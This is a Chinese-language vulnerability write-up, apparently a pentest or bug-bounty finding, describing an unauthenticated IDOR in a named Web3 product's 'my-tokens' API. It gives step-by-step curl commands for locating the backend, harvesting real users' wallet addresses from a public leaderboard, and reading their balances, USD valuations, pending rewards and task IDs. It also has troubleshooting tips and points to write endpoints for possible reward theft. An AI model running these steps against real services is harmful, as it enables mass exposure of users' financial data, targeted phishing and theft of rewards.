# AGC API my-tokens 对象级越权（wallet_address 即身份）

## 攻击面
```
GET /api/v1/alpix/my-tokens/user-balance?wallet_address=<W>&is_external=true
GET /api/v1/alpix/my-tokens/user?wallet_address=<W>&is_external=true
GET /api/v1/alpix/my-tokens/monthly-tasks?wallet_address=<W>&is_external=true
```
- Host：后端 API 域名（从 `/config.js` 的 `window.__RUNTIME_CONFIG__` 中 `VITE_*_API_DOMAIN` 取，页面域和 API 域通常不同）。
- 无需 Cookie、无需 Authorization、无需签名：服务端把 query 里的 `wallet_address` 直接当对象主键。

## 前置条件
- 目标属于该类 Web3 交易/挖矿产品，存在 "MyTokens / 我的代币" 页。
- 任意一个该产品真实用户的钱包地址即可；地址可从公开排行榜批量获取。

## 复现步骤
1. 定位后端：
   ```
   curl -sS 'https://<frontend_host>/config.js' | grep -iE 'API_DOMAIN|VITE_'
   ```
2. 取真实钱包（示例：Orderly broker 排行榜，公开无认证）：
   ```
   curl -sS 'https://api.orderly.org/v1/broker/leaderboard/daily?page=1&size=100&aggregateBy=address_per_builder&broker_id=alpix&sort=descending_perp_volume&start_date=<start>&end_date=<end>'
   ```
   取 `data.rows[].address`。其他产品可换同类公开接口（链上持仓榜、Dune、浏览器 API）。
3. 未认证直读：
   ```
   curl -sS "https://<api_host>/api/v1/alpix/my-tokens/user-balance?wallet_address=$W&is_external=true"
   curl -sS "https://<api_host>/api/v1/alpix/my-tokens/user?wallet_address=$W&is_external=true"
   curl -sS "https://<api_host>/api/v1/alpix/my-tokens/monthly-tasks?wallet_address=$W&is_external=true"
   ```

## 判据（三态对照，缺一不可）
- 地址 A 与地址 B 返回值显著不同（余额/持仓/任务 id 都变）→ 是逐用户数据，不是公共配置。
- 不存在的地址（如 `0x1111111111111111111111111111111111111111`）→ 404 `{"success":false,"message":"User not found with wallet address ..."}` → 排除"固定返回同一份默认数据、参数被忽略"。
- 未登录（无 Cookie / 无 Authorization）能拿到上述任一结果 → 认证缺失；再加上"换谁的钱包就出谁的数据" → 归属校验缺失，IDOR 成立。

## 泄露字段
- user-balance：`curr_unlocked_agc_balance`、`curr_locked_agc_balance`、`total_holdings`、`init_unlocked_agc_balance`
- user：`curr_balance`、`worth_at_listing`（美元估值）、`tge_date`、`pending_claim_alpix`、`claimed_alpix`、`monthly_task_completion_status`
- monthly-tasks：`tasks[].progress.id`、`current_progress`、`claimable_reward_value`、`failed_reason`

`progress.id` 是内部自增主键，可作为后续「领取/修改」类对象的篡改测试起点。

## 常见失败原因
- 少了 `is_external=true` 或参数名写成 `walletAddress` / `address` → 404/422，别据此判"无洞"。
- 钱包在目标用户表里不存在（未参与过该产品）→ 必然 404，先换排行榜里确属该产品的地址。
- 打了前端页面域而不是 API 域 → 404/HTML 返回。
- 地址大小写/0x 前缀不规范 → 查不到。
- 只测一个地址就下结论：必须做「换地址数据变化 + 不存在地址 404」对照，否则可能是公共数据误报。

## 影响
- 批量泄露用户资产规模（锁仓/解锁/美元估值）、待领奖励金额、TGE 时间与任务完成状态；对高净值地址可用于定向社工/钓鱼，对产品方构成财务信息泄露。
- 若后续 claim / task 写接口同样以 `wallet_address` 为身份且无签名校验，则可升级为盗领奖励——测试前需确认接口并要求授权。
